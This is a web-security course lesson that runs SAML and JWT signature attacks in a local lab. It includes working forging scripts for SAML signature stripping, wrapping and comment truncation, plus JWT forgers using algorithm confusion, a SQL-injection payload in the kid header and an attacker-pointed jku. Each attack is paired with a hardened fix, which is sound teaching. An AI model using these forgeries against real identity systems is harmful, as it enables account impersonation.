# Lesson 21.17: SAML and JWT signature flaws

Module 21: Web and API security · about 110 minutes · status: reviewed · facts checked 2026-12-03

## Why this matters

On December 16, 2025, CISA added CVE-2025-59718 to its catalog of vulnerabilities exploited in real attacks. NVD's description is one line: Fortinet's FortiOS, FortiProxy and FortiSwitchManager let an unauthenticated attacker bypass FortiCloud single sign-on with a crafted SAML response. NVD files it under CWE-347, Improper Verification of Cryptographic Signature, and Fortinet scored it 9.8. Six months later, on June 29, 2026, CISA added CVE-2026-48558: SimpleHelp, when set up for OpenID Connect sign-in, accepted identity tokens without verifying their signature, so a forged token with any identity in it gave a fully signed-in technician session. Same weakness, same catalog.

Both products had a signature to check, and an identity provider that signed correctly. The flaw was in the service that received the signed statement: what it checked, and what it read afterward. [Tokens and JWTs](../10_Identity_and_access/10-06_tokens.md) (Lesson 10.6) showed the first rule, pin the algorithm, against `alg:none`. This lesson goes through the mistakes that remain once a service believes it verifies signatures: reading a SAML assertion the signature doesn't cover, letting an RSA public key act as an HMAC secret, and letting the token pick its own key.

## Before you start

- Recall SAML assertions, the identity provider's signing key and the trust a service provider places in it from [Single sign-on and federation](../10_Identity_and_access/10-05_sso.md) (Lesson 10.5).
- Recall JWT structure, `HS256` and `RS256`, algorithm pinning, `kid` and `jku`, and the claim checks from [Tokens and JWTs](../10_Identity_and_access/10-06_tokens.md) (Lesson 10.6). This lesson runs the attacks that lesson described.
- Recall lxml and XML parsing from [Template, XML and object injection](21-10_template-and-xml-injection.md) (Lesson 21.10). The service provider here parses with that lesson's fix in place, so XXE isn't the way in.
- Recall the ModSecurity firewall with the Core Rule Set from [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9).
- A terminal: WSL2 Ubuntu 24.04 (or an Ubuntu 24.04 VM) as an ordinary user, with Python 3, curl and OpenSSL, and the venv `~/m21-venv` from [The browser security model](21-01_browser-security.md) (Lesson 21.1).
- Three pinned Python packages in that venv: lxml, signxml and PyJWT. signxml signs and verifies XML signatures and pulls in lxml, cryptography and certifi. The next block installs them. It needs internet and no sudo, changes only `~/m21-venv`, and makes the venv first if you skipped [The browser security model](21-01_browser-security.md) (Lesson 21.1). lxml 6.2.1 is already there if you did [Template, XML and object injection](21-10_template-and-xml-injection.md) (Lesson 21.10).

**Linux**

```bash
# Make the Module 21 venv if it doesn't exist yet (an existing venv is left alone)
[ -d ~/m21-venv ] || python3 -m venv ~/m21-venv
# Install the three packages at the versions the course ran (-q prints only problems)
~/m21-venv/bin/pip install -q lxml==6.2.1 signxml==5.4.0 PyJWT==2.15.1
# Print the versions now installed, and OpenSSL's
~/m21-venv/bin/pip list 2>/dev/null | grep -i -E '^(lxml|signxml|pyjwt|cryptography) '; openssl version
```

```text
cryptography         50.0.2
lxml                 6.2.1
PyJWT                2.15.1
signxml              5.4.0
OpenSSL 3.0.13 30 Jan 2024 (Library: OpenSSL 3.0.13 30 Jan 2024)
```

- For the firewall example only: ModSecurity and the Core Rule Set from [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9). Without them, skip that one block.
- For Try it Part 4 only: Podman, which [Single sign-on and federation](../10_Identity_and_access/10-05_sso.md) (Lesson 10.5) installs in its Try it Part 7 (the PC & lab setup page "Podman" has the one sudo line), an internet connection for one download, and about 600 MB of free disk space. Podman and OWASP WebGoat are free. Part 4's outputs were captured on December 13, 2026 in WSL2 Ubuntu 24.04.5 with Podman 4.9.3, Python 3.12.3 and WebGoat 2026.5. If you can't run containers, do Part 4 from the outputs shown and in Check your answers.

The course ran every block on December 3, 2026 in WSL2 Ubuntu 24.04 with Python 3.12.3 and the versions above; signxml 5.4.0 was released that same day. Keys, IDs and times differ on every run. The users and keys are made up. Every service listens on `127.0.0.1` only and stops at the end of its block, and names ending in `.localhost` reach that address, as in [OAuth flaws and subdomain takeover](21-16_oauth-flaws-and-subdomain-takeover.md) (Lesson 21.16).

You read Python in this lesson. [Reading Python and Bash scripts](../03_Linux_fundamentals/03-09_reading-python-and-bash-scripts.md) (Lesson 3.9) shows how.

## What you'll be able to do

- Get past a SAML service provider that treats the signature as optional, reads outside the signed assertion, or reads only part of the signed text, and fix it.
- Forge a JWT through algorithm confusion and, in OWASP WebGoat, with `alg` `none`, and show why pinning the algorithm stops both.
- Abuse a `kid` that reaches a database query and a `jku` the service follows, and fix both with a key set known in advance.
- Say what each service's log and the firewall show of each attack.

## SAML signatures the service provider misreads

### The problem

The research wiki signs users in with SAML from Northstar's identity provider. Joe Doe (`jdoe`) wrote its receiving side, the Assertion Consumer Service at `/acs`, in an afternoon. It verifies the signature with signxml and the identity provider's certificate from its metadata, and it reads the user's name from the first `NameID` in the document. A test identity provider Joe used once didn't sign, so the code checks the signature only when there is one. Mallory (`mallory`) has an ordinary account at the identity provider, `mallory@mallory.example`, and a second she registered with an address on a domain she owns: `dana@northstar.localhost.mallory.example`.

### Verified, but which part?

A signed SAML response is an XML document in which one element, usually the assertion, carries a `ds:Signature`. Inside the signature, a `Reference` names the element it covers by its `ID`. Verifying proves that element is unchanged; it says nothing about the rest of the document. Joe's code makes three mistakes about that gap.

- **The signature is optional.** Remove it, change the name, and the response is never checked. That's **signature exclusion**: an attack on a verifier that skips verification when the signature is missing instead of refusing the message.
- **It reads outside what was signed.** The attacker keeps the genuine signed assertion, so verification passes, and puts a second, unsigned assertion naming Dana (`dana`) in front of it. The code's search for "the first `NameID`" finds the unsigned one. That's **XML signature wrapping**: moving or adding elements so that the signature still verifies over one part of the document while the service acts on another. OWASP's SAML Security Cheat Sheet says wrapping attacks against SAML were described in 2012, and tells service providers to check that the exact assertion used for sign-in is the one the validated signature protects. NVD's entry for CVE-2025-25291 describes a signature wrapping attack on the Ruby SAML library, possible because two XML parsers inside it built different documents from the same input.
- **It reads part of the signed text.** The signature is computed over a canonical form of the XML. By default, signxml uses Canonical XML 1.1 without comments, and in the course's run a comment added inside a signed value left the signature valid. In the same run, lxml's `.text` returned only the text in front of the comment. The signxml documentation names this comment-induced truncation as an example of trusting data that was never signed, and its rule for both cases is to trust only the data `verify()` returns.

![A SAML response where the signature's Reference covers only the assertion with ID a1, and three mistakes about the rest: signature exclusion, signature wrapping that puts an unsigned assertion first, and comment truncation inside a signed value. The fix is to trust only what verify() returns.](assets/21-17-signed-part.svg)

### Worked example: four responses to the found wiki

The block makes the lab folder and writes eight files. `issue.py` is the identity provider's signing side: it signs a SAML response or a JWT for a user with the identity provider's key. `sp_app.py` is the wiki, `found` or `fixed`; it parses with `resolve_entities=False` and `no_network=True`. `saml_forge.py` is Mallory's tool: it edits a genuine response three ways. The others serve the next two sections: `api_app.py`, `jwt_forge.py` and `jwks.py` for tokens, `splog.py` to print both services' logs, and `lab.sh` with the helpers. Then it makes the identity provider's key and certificate with OpenSSL, and Mallory's own key for later.

Mallory signs in as herself and keeps the genuine response the identity provider issued, as anyone can from their own browser's form post. She does the same with her look-alike account. The block posts the genuine response and the three edits to the found wiki.

**Linux**

```bash
# Make the lab folder with an attacker subfolder, and move into it
mkdir -p ~/m21lab/signed/attacker && cd ~/m21lab/signed
# Write issue.py: the identity provider's signing side, for SAML responses and JWTs
cat > issue.py <<'PY'
"""Teaching lab: the identity provider's signing side. It signs SAML responses and JWTs for a user, with the keys made in
the first block. Made-up users. Usage: python3 issue.py saml USER   (prints a base64 SAMLResponse)
                                       python3 issue.py jwt USER    (prints an RS256 access token for the reports API)"""
import base64, datetime, secrets, sys, time
from lxml import etree
from signxml import XMLSigner
import jwt

kind, user = sys.argv[1], sys.argv[2]
IDP, SP = 'http://idp.northstar.localhost', 'http://wiki.northstar.localhost'
key = open('idp.key', 'rb').read()
if kind == 'jwt':
    now = int(time.time())
    claims = {'iss': IDP, 'sub': user, 'aud': 'reports', 'iat': now, 'exp': now + 600}
    print(jwt.encode(claims, key, algorithm='RS256', headers={'kid': 'idp-2026'}))
    sys.exit()
later = (datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(minutes=5)).strftime('%Y-%m-%dT%H:%M:%SZ')
aid = '_a' + secrets.token_hex(8)
root = etree.fromstring(
    '<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" '
    'ID="_r%s" Version="2.0" Destination="%s/acs"><saml:Issuer>%s</saml:Issuer>'
    '<saml:Assertion ID="%s" Version="2.0"><saml:Issuer>%s</saml:Issuer>'
    '<ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#" Id="placeholder"/>'
    '<saml:Subject><saml:NameID>%s</saml:NameID></saml:Subject>'
    '<saml:Conditions NotOnOrAfter="%s"><saml:AudienceRestriction><saml:Audience>%s</saml:Audience>'
    '</saml:AudienceRestriction></saml:Conditions></saml:Assertion></samlp:Response>'
    % (secrets.token_hex(8), SP, IDP, aid, IDP, user, later, SP))
a = root.find('{urn:oasis:names:tc:SAML:2.0:assertion}Assertion')
root.replace(a, XMLSigner().sign(a, key=key, cert=open('idp.crt', 'rb').read(), reference_uri=aid))
print(base64.b64encode(etree.tostring(root)).decode())
PY
# Write sp_app.py: the wiki's SAML receiver in found or fixed mode, logging each response it gets
cat > sp_app.py <<'PY'
"""Teaching lab: the research wiki, a SAML service provider, in found or fixed mode. POST /acs with SAMLResponse (base64).
Binds to 127.0.0.1 only. Usage: python3 sp_app.py found|fixed PORT"""
import base64, datetime, json, sys, time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs
from lxml import etree
from signxml import XMLVerifier, SignatureConfiguration

MODE, PORT = sys.argv[1], int(sys.argv[2])
NS = {'samlp': 'urn:oasis:names:tc:SAML:2.0:protocol', 'saml': 'urn:oasis:names:tc:SAML:2.0:assertion',
      'ds': 'http://www.w3.org/2000/09/xmldsig#'}
ME = 'http://wiki.northstar.localhost'
CERT = open('idp.crt').read()                                  # the identity provider's certificate, from its metadata
PARSER = etree.XMLParser(resolve_entities=False, no_network=True)  # no XXE (Lesson 21.10)
SEEN = set()
LOG = open('%s-sp.log' % MODE, 'a')


def found_check(doc):
    if doc.find('.//ds:Signature', NS) is not None:            # "the test IdP doesn't sign, so only check if signed"
        XMLVerifier().verify(doc, x509_cert=CERT)
    return doc.find('.//saml:NameID', NS).text                 # the first NameID in the document


def fixed_check(doc):
    result = XMLVerifier().verify(doc, x509_cert=CERT, expect_config=SignatureConfiguration(expect_references=1))
    a = result.signed_xml                                      # only what the signature covers
    if a.tag != '{%s}Assertion' % NS['saml']:
        raise ValueError('the signed element is not an assertion')
    if a.findtext('saml:Conditions/saml:AudienceRestriction/saml:Audience', namespaces=NS) != ME:
        raise ValueError('wrong audience')
    end = a.find('saml:Conditions', NS).get('NotOnOrAfter')
    if datetime.datetime.now(datetime.timezone.utc) >= datetime.datetime.strptime(end, '%Y-%m-%dT%H:%M:%S%z'):
        raise ValueError('assertion expired')
    if a.get('ID') in SEEN:
        raise ValueError('assertion already used')
    SEEN.add(a.get('ID'))
    return ''.join(a.find('saml:Subject/saml:NameID', NS).itertext())   # all of the text, never .text


class SP(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def do_POST(self):
        form = parse_qs(self.rfile.read(int(self.headers.get('Content-Length') or 0)).decode())
        entry = {'time': time.strftime('%H:%M:%S'), 'path': self.path}
        try:
            doc = etree.fromstring(base64.b64decode(form['SAMLResponse'][0]), PARSER)
            entry.update(assertions=[a.get('ID') for a in doc.iterfind('.//saml:Assertion', NS)],
                         signed=[r.get('URI') for r in doc.iterfind('.//ds:Reference', NS)])
            user = found_check(doc) if MODE == 'found' else fixed_check(doc)
            entry.update(user=user, decision='signed in')
            body, code = 'signed in to the wiki as %s' % user, 200
        except Exception as e:
            entry.update(decision='refused: %s: %s' % (type(e).__name__, str(e)[:90]))
            body, code = 'refused: %s' % str(e)[:90], 403
        LOG.write(json.dumps(entry) + '\n'); LOG.flush()
        self.send_response(code)
        self.send_header('Content-Type', 'text/html')
        self.end_headers()
        self.wfile.write(('<p id="r">%s</p>' % body).encode())


ThreadingHTTPServer(('127.0.0.1', PORT), SP).serve_forever()
PY
# Write saml_forge.py: mallory's three edits to a genuine response
cat > saml_forge.py <<'PY'
"""Teaching lab: the attacker's edits to a genuine, signed SAML response that the IdP issued for the attacker's own account.
Usage: python3 saml_forge.py strip|wrap|comment FILE   (FILE holds the base64 response; prints the edited one in base64)
  strip    remove the signature and change the NameID to dana's
  wrap     keep the signed assertion and put an unsigned copy, naming dana, in front of it
  comment  split the signed NameID with an XML comment, right after dana's address"""
import base64, copy, sys
from lxml import etree

NS = {'saml': 'urn:oasis:names:tc:SAML:2.0:assertion', 'ds': 'http://www.w3.org/2000/09/xmldsig#'}
DANA = 'dana@northstar.localhost'
mode = sys.argv[1]
root = etree.fromstring(base64.b64decode(open(sys.argv[2]).read()))
signed = root.find('saml:Assertion', NS)
if mode == 'strip':
    sig = signed.find('ds:Signature', NS)
    signed.remove(sig)
    signed.find('.//saml:NameID', NS).text = DANA
elif mode == 'wrap':
    evil = copy.deepcopy(signed)
    evil.remove(evil.find('ds:Signature', NS))
    evil.set('ID', '_evil')
    evil.find('.//saml:NameID', NS).text = DANA
    signed.addprevious(evil)
elif mode == 'comment':
    nid = signed.find('.//saml:NameID', NS)
    assert nid.text.startswith(DANA), 'needs a response for an account whose name starts with ' + DANA
    rest = nid.text[len(DANA):]
    nid.text = DANA
    c = etree.Comment('')
    c.tail = rest
    nid.append(c)
print(base64.b64encode(etree.tostring(root)).decode())
PY
# Write api_app.py: the reports API in found or fixed mode, logging each token's header
cat > api_app.py <<'PY'
"""Teaching lab: the reports API, which accepts JWT access tokens from the identity provider, in found or fixed mode.
GET /api/reports with Authorization: Bearer TOKEN. Binds to 127.0.0.1 only. Usage: python3 api_app.py found|fixed PORT"""
import base64, hashlib, hmac, json, sqlite3, sys, time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.request import urlopen
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding, rsa
import jwt

MODE, PORT = sys.argv[1], int(sys.argv[2])
ISS = 'http://idp.northstar.localhost'
DB = sqlite3.connect(':memory:', check_same_thread=False)      # the found API's key table: kid -> public key
DB.execute('CREATE TABLE keys (kid TEXT, pem TEXT)')
DB.execute('INSERT INTO keys VALUES (?, ?)', ('idp-2026', open('idp.pub').read()))
JWKS = {k['kid']: jwt.PyJWK(k) for k in json.load(open('idp-jwks.json'))['keys']}   # fixed: keys known in advance
LOG = open('%s-api.log' % MODE, 'a')


def b64(part):
    return base64.urlsafe_b64decode(part + '=' * (-len(part) % 4))


def found_verify(token):
    h64, p64, s64 = token.split('.')
    header, claims = json.loads(b64(h64)), json.loads(b64(p64))
    if 'jku' in header:                                           # "keys rotate; fetch them from where the token says"
        keys = json.load(urlopen(header['jku'], timeout=5))['keys']
        key = jwt.PyJWK([k for k in keys if k['kid'] == header.get('kid')][0]).key
        pem = key.public_bytes(serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo).decode()
    else:
        row = DB.execute("SELECT pem FROM keys WHERE kid = '%s'" % header.get('kid')).fetchone()
        if not row:
            raise ValueError('unknown kid')
        pem = row[0]
    signed, sig = (h64 + '.' + p64).encode(), b64(s64)
    if header['alg'] == 'HS256':                                  # the token says how to check it
        if not hmac.compare_digest(hmac.new(pem.encode(), signed, hashlib.sha256).digest(), sig):
            raise ValueError('bad HS256 signature')
    elif header['alg'] == 'RS256':
        serialization.load_pem_public_key(pem.encode()).verify(sig, signed, padding.PKCS1v15(), hashes.SHA256())
    else:
        raise ValueError('unsupported alg')
    if claims.get('aud') != 'reports':
        raise ValueError('wrong audience')
    return claims


def fixed_verify(token):
    kid = jwt.get_unverified_header(token).get('kid')             # only to pick a key we already have
    if kid not in JWKS:
        raise ValueError('unknown kid')
    return jwt.decode(token, JWKS[kid].key, algorithms=['RS256'], audience='reports', issuer=ISS,
                      options={'require': ['exp', 'iss', 'aud', 'sub']})


class API(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def do_GET(self):
        token = (self.headers.get('Authorization') or '').removeprefix('Bearer ')
        entry = {'time': time.strftime('%H:%M:%S'), 'path': self.path}
        try:
            entry['header'] = json.loads(b64(token.split('.')[0]))
            claims = found_verify(token) if MODE == 'found' else fixed_verify(token)
            entry.update(sub=claims['sub'], decision='allowed')
            code, body = 200, {'reports_for': claims['sub'], 'reports': ['soil survey plan (made up)']}
        except Exception as e:
            entry.update(decision='refused: %s: %s' % (type(e).__name__, str(e)[:80]))
            code, body = 401, {'error': str(e)[:80]}
        LOG.write(json.dumps(entry) + '\n'); LOG.flush()
        self.send_response(code)
        self.send_header('Content-Type', 'application/json')
        self.end_headers()
        self.wfile.write(json.dumps(body).encode())


ThreadingHTTPServer(('127.0.0.1', PORT), API).serve_forever()
PY
# Write jwt_forge.py: mallory's three tokens claiming to be dana
cat > jwt_forge.py <<'PY'
"""Teaching lab: the attacker's token builder. Every token claims sub=dana for the reports API.
Usage: python3 jwt_forge.py confusion   HS256, signed with the bytes of the identity provider's public key (idp.pub)
       python3 jwt_forge.py kid         HS256, signed with mallory's own secret, kid smuggling that secret into the key query
       python3 jwt_forge.py jku         RS256, signed with mallory's own key (mallory.key), jku pointing at her key set"""
import base64, hashlib, hmac, json, sys, time
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding


def b64(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b'=').decode()


mode = sys.argv[1]
now = int(time.time())
claims = {'iss': 'http://idp.northstar.localhost', 'sub': 'dana', 'aud': 'reports', 'iat': now, 'exp': now + 600}
if mode == 'confusion':
    header, secret = {'alg': 'HS256', 'typ': 'JWT', 'kid': 'idp-2026'}, open('idp.pub').read()
elif mode == 'kid':
    secret = 'mallory-chose-this'
    header = {'alg': 'HS256', 'typ': 'JWT', 'kid': "none' UNION SELECT '%s" % secret}
else:
    header = {'alg': 'RS256', 'typ': 'JWT', 'kid': 'mallory-1', 'jku': 'http://localhost:21179/jwks.json'}
signed = (b64(json.dumps(header).encode()) + '.' + b64(json.dumps(claims).encode())).encode()
if mode == 'jku':
    key = serialization.load_pem_private_key(open('mallory.key', 'rb').read(), None)
    sig = key.sign(signed, padding.PKCS1v15(), hashes.SHA256())
else:
    sig = hmac.new(secret.encode(), signed, hashlib.sha256).digest()
print(signed.decode() + '.' + b64(sig))
PY
# Write jwks.py: print a JSON Web Key Set for one RSA key
cat > jwks.py <<'PY'
"""Teaching tool: print a JSON Web Key Set holding the public half of one RSA key. Usage: python3 jwks.py KEY_FILE KID"""
import json, sys
from cryptography.hazmat.primitives import serialization
from jwt.algorithms import RSAAlgorithm

key = serialization.load_pem_private_key(open(sys.argv[1], 'rb').read(), None).public_key()
jwk = json.loads(RSAAlgorithm.to_jwk(key))
jwk.update(kid=sys.argv[2], alg='RS256', use='sig')
print(json.dumps({'keys': [jwk]}))
PY
# Write splog.py: print the wiki's or the API's log one request per line
cat > splog.py <<'PY'
"""Print the wiki's or the reports API's log one request per line (teaching tool). Usage: python3 splog.py LOG"""
import json, sys
for line in open(sys.argv[1]):
    e = json.loads(line)
    if 'assertions' in e or 'signed' in e:                       # the wiki (SAML)
        print('assertions=%s signed=%s user=%s -> %s' % (
            ','.join(e.get('assertions', [])) or '-', ','.join(e.get('signed', [])) or 'none', e.get('user', '-'), e['decision']))
    else:                                                         # the reports API (JWT)
        h = e.get('header', {})
        print('alg=%s kid=%s jku=%s sub=%s -> %s' % (h.get('alg'), str(h.get('kid'))[:44], h.get('jku', '-'),
                                                    e.get('sub', '-'), e['decision']))
PY
# Write lab.sh: wait_port, call, the venv's Python as PY, the two addresses, and acs and api to send a response or a token
cat > lab.sh <<'SH'
# Helpers for this lesson: every name ends in .localhost, which always means this machine (127.0.0.1).
wait_port() { for i in $(seq 50); do (echo > /dev/tcp/127.0.0.1/$1) 2>/dev/null && return; sleep 0.2; done; echo "port $1 not ready"; }
call() { curl --noproxy '*' -s -m 20 "$@"; }
PY="$HOME/m21-venv/bin/python3"
SP=http://wiki.northstar.localhost:21171; API=http://api.northstar.localhost:21172
# acs LABEL FILE: post the base64 SAMLResponse in FILE to the wiki and print its answer
acs() { printf '%-24s ' "$1"; call --data-urlencode "SAMLResponse@$2" "$SP/acs" | sed 's/<[^>]*>//g'; echo; }
# api LABEL FILE: call the reports API with the token in FILE and print its answer
api() { printf '%-24s ' "$1"; call -H "Authorization: Bearer $(cat $2)" "$API/api/reports"; echo; }
SH
# Load the helpers
. ./lab.sh
# Make the identity provider's RSA key and a self-signed certificate for it, with serial number 1
openssl req -x509 -newkey rsa:2048 -nodes -keyout idp.key -out idp.crt -days 30 -subj "/CN=idp.northstar.localhost" -set_serial 1 2>/dev/null
# Save the identity provider's public key on its own, as its key set would publish it
openssl pkey -in idp.key -pubout -out idp.pub
# Make mallory's own RSA key, for the last section
openssl genpkey -algorithm RSA -pkeyopt rsa_keygen_bits:2048 -out mallory.key 2>/dev/null
# The identity provider signs a response for mallory's own account, and one for her look-alike account
$PY issue.py saml mallory@mallory.example > mallory.b64; $PY issue.py saml dana@northstar.localhost.mallory.example > lookalike.b64
# mallory makes the stripped and wrapped responses from her own, and the comment one from the look-alike
$PY saml_forge.py strip mallory.b64 > strip.b64; $PY saml_forge.py wrap mallory.b64 > wrap.b64; $PY saml_forge.py comment lookalike.b64 > comment.b64
# Show the signed NameID of the comment response as the wiki receives it
base64 -d comment.b64 | grep -o '<saml:NameID>.*</saml:NameID>'
# Start the found wiki on 21171 in the background and wait for it
$PY sp_app.py found 21171 & S=$!; wait_port 21171
# Post mallory's genuine response, then the three edits
acs genuine mallory.b64; acs stripped strip.b64; acs wrapped wrap.b64; acs comment comment.b64
# Stop the wiki and wait for it to exit
kill $S; wait 2>/dev/null
# Keep a copy of the found wiki's log for Try it Part 3, then show it
cp found-sp.log saml-found.log; python3 splog.py found-sp.log
```

```text
<saml:NameID>dana@northstar.localhost<!---->.mallory.example</saml:NameID>
genuine                  signed in to the wiki as mallory@mallory.example
stripped                 signed in to the wiki as dana@northstar.localhost
wrapped                  signed in to the wiki as dana@northstar.localhost
comment                  signed in to the wiki as dana@northstar.localhost
assertions=_a0af286eb6a69c837 signed=#_a0af286eb6a69c837 user=mallory@mallory.example -> signed in
assertions=_a0af286eb6a69c837 signed=none user=dana@northstar.localhost -> signed in
assertions=_evil,_a0af286eb6a69c837 signed=#_a0af286eb6a69c837 user=dana@northstar.localhost -> signed in
assertions=_ac7dc66c520794cdb signed=#_ac7dc66c520794cdb user=dana@northstar.localhost -> signed in
```

Every edit signed Mallory in as `dana`. Read the log for the signs. The stripped response had an assertion and no signature at all. The wrapped one had two assertions, `_evil` first, and a signature that covers only the second: the signed name was Mallory's, and the wiki used Dana's. The comment response looks perfect, one assertion, signed and verified; the comment sits inside the name, and the wiki read only the text in front of it. Nothing in that log line would make a reviewer look twice, which is why the comment trick is the hardest of the three to catch after the fact.

### Worked example: trust only what verify() returns

The fixed wiki always verifies, against the pinned certificate, and expects exactly one reference. Then it works only on `result.signed_xml`, the element the signature covers, as signxml's documentation says. It checks that the element is an assertion, that its `Audience` is the wiki and that `NotOnOrAfter` hasn't passed, refuses an assertion ID it has already used, and reads the name with `itertext()`, which joins all the text. The block posts the three edits, then Mallory's genuine response.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/signed && . ./lab.sh
# Start the fixed wiki on 21171 in the background and wait for it
$PY sp_app.py fixed 21171 & S=$!; wait_port 21171
# Post the three edits, then mallory's genuine response
acs stripped strip.b64; acs wrapped wrap.b64; acs comment comment.b64; acs genuine mallory.b64
# Stop the wiki and wait for it to exit
kill $S; wait 2>/dev/null
# Show the fixed wiki's log
python3 splog.py fixed-sp.log
```

```text
stripped                 refused: Expected to find XML element Signature in {urn:oasis:names:tc:SAML:2.0:protocol}Response u
wrapped                  signed in to the wiki as mallory@mallory.example
comment                  signed in to the wiki as dana@northstar.localhost.mallory.example
genuine                  refused: assertion already used
assertions=_a0af286eb6a69c837 signed=none user=- -> refused: InvalidInput: Expected to find XML element Signature in {urn:oasis:names:tc:SAML:2.0:protocol}Response u
assertions=_evil,_a0af286eb6a69c837 signed=#_a0af286eb6a69c837 user=mallory@mallory.example -> signed in
assertions=_ac7dc66c520794cdb signed=#_ac7dc66c520794cdb user=dana@northstar.localhost.mallory.example -> signed in
assertions=_a0af286eb6a69c837 signed=#_a0af286eb6a69c837 user=- -> refused: ValueError: assertion already used
```

The stripped response was refused for having no signature. The wrapped one signed in Mallory, the name the signature actually covers, and the comment one signed in her look-alike account by its full name. Neither attack reached Dana. Mallory's genuine response was then refused, because the wrapped copy had already used its assertion ID: the replay check treats the same signed assertion arriving twice as one sign-in too many.

### Check your understanding

1. The wrapped response passed signature verification on the found wiki. Why did the wiki still sign in Dana?
2. How can a comment be added inside a signed `NameID` without breaking the signature, and why did the found wiki read the wrong name?
3. What single rule does the fixed wiki follow that defeats both wrapping and the comment?

## Algorithm confusion

### The problem

The reports API accepts access tokens from the identity provider. The tokens are `RS256`: the identity provider signs with its private key, and the API verifies with the public key, which it keeps in a small table by key ID. Joe's verifier reads the token's `alg` and runs whichever check it names, because "some of the old internal tools still send HS256". Maya Patel (`mpatel`) points out that the public key is public: it's in the identity provider's key set for anyone to download.

### One key, two meanings

`HS256` is an HMAC with a shared secret; `RS256` is an RSA signature checked with a public key. A verifier that lets the token choose runs HMAC with whatever key it has for that token. For an `RS256` issuer, the only key it has is the public key. So Mallory takes the public key's bytes, writes claims naming Dana, sets `alg` to `HS256`, and computes the HMAC herself with those bytes as the secret. The verifier repeats exactly that computation and gets the same answer. That is **algorithm confusion**: getting a verifier to check a token with a different algorithm than the key was made for, so that a value meant to be public works as a secret. [Tokens and JWTs](../10_Identity_and_access/10-06_tokens.md) (Lesson 10.6) explained it; here it runs.

RFC 8725, the JWT best practices, closes it from two sides in section 3.1: libraries must let the caller choose the algorithms it accepts and use no others, and each key must be used with exactly one algorithm. PyJWT shows both. Its `decode` takes the caller's `algorithms` list, and in the course's run it also refused to use an RSA public key as an HMAC secret at all. NVD's entry for CVE-2022-29217 records that PyJWT itself once allowed the token to choose when an application accepted every algorithm, fixed in version 2.4.0.

### Worked example: a token signed with the public key

Mallory gets a genuine token for her own account, then builds the forged one with `jwt_forge.py confusion`: `HS256`, `kid` `idp-2026`, claims naming Dana, and an HMAC keyed with the contents of `idp.pub`. Both go to the found API. The block first saves the identity provider's key set, `idp-jwks.json`, which the fixed API loads.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/signed && . ./lab.sh
# Save the identity provider's key set: the public half of idp.key under the key ID idp-2026
$PY jwks.py idp.key idp-2026 > idp-jwks.json
# The identity provider issues mallory a genuine token, and mallory forges one with the public key as an HMAC secret
$PY issue.py jwt mallory > mallory.jwt; $PY jwt_forge.py confusion > confusion.jwt
# Start the found API on 21172 in the background and wait for it
$PY api_app.py found 21172 & A=$!; wait_port 21172
# Call the API with each token
api genuine mallory.jwt; api confusion confusion.jwt
# Stop the API and wait for it to exit
kill $A; wait 2>/dev/null
# Show the found API's log
python3 splog.py found-api.log
```

```text
genuine                  {"reports_for": "mallory", "reports": ["soil survey plan (made up)"]}
confusion                {"reports_for": "dana", "reports": ["soil survey plan (made up)"]}
alg=RS256 kid=idp-2026 jku=- sub=mallory -> allowed
alg=HS256 kid=idp-2026 jku=- sub=dana -> allowed
```

The forged token got Dana's reports. The log shows the tell plainly: an `HS256` token under a key ID whose key is an RSA key. No genuine token from this identity provider is ever `HS256`.

### Worked example: the caller chooses

The fixed API uses PyJWT. It looks the `kid` up in the key set it loaded at startup, and calls `jwt.decode` with `algorithms=['RS256']`, the audience, the issuer and the claims it requires.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/signed && . ./lab.sh
# Start the fixed API on 21172 in the background and wait for it
$PY api_app.py fixed 21172 & A=$!; wait_port 21172
# Call the API with each token
api genuine mallory.jwt; api confusion confusion.jwt
# Stop the API and wait for it to exit
kill $A; wait 2>/dev/null
# Show the fixed API's log
python3 splog.py fixed-api.log
```

```text
genuine                  {"reports_for": "mallory", "reports": ["soil survey plan (made up)"]}
confusion                {"error": "The specified alg value is not allowed"}
alg=RS256 kid=idp-2026 jku=- sub=mallory -> allowed
alg=HS256 kid=idp-2026 jku=- sub=- -> refused: InvalidAlgorithmError: The specified alg value is not allowed
```

PyJWT refused the forged token before touching the key, because `HS256` isn't in the list the API passed.

### Check your understanding

4. Why could Mallory compute a valid `HS256` signature without any secret?
5. Which two rules in RFC 8725 section 3.1 each stop algorithm confusion?

## Untrusted key headers, kid and jku

### The problem

The identity provider will rotate keys, so Joe made the found API find keys by the token's `kid` in its key table, with a query built by pasting the `kid` into SQL. For partners, it also follows a `jku` header: a URL where the token says its key set can be downloaded. Maya asks who writes those headers.

### The token picks its own key

The header is part of the token, and the attacker writes the token. RFC 7515 defines `kid` as a hint whose structure is unspecified, and `jku` as a URL of a key set; RFC 8725 section 3.10 warns that a `kid` used in a lookup must be validated or sanitized against SQL or LDAP injection, and that blindly following a `jku` or `x5u` URL can cause server-side request forgery, so the URL should be matched against an allowlist. The found API makes both mistakes.

- **`kid` in a query.** Mallory's `kid` is `none' UNION SELECT 'mallory-chose-this`. The query finds no key named `none`, and the `UNION` adds a row holding Mallory's text, which the API then uses as the key. With `alg` set to `HS256`, she signs with that same text. This is the SQL injection of [Injection: when data becomes code](../08_Scripting_automation_and_version_control/08-05_injection.md) (Lesson 8.5), arriving through a token header.
- **`jku` followed.** Mallory publishes a **JSON Web Key Set (JWKS)**, a JSON document listing public keys, each with its `kid`, on her own site, signs an `RS256` token with her own private key, and points `jku` at her key set. The API downloads it and verifies her signature with her key.

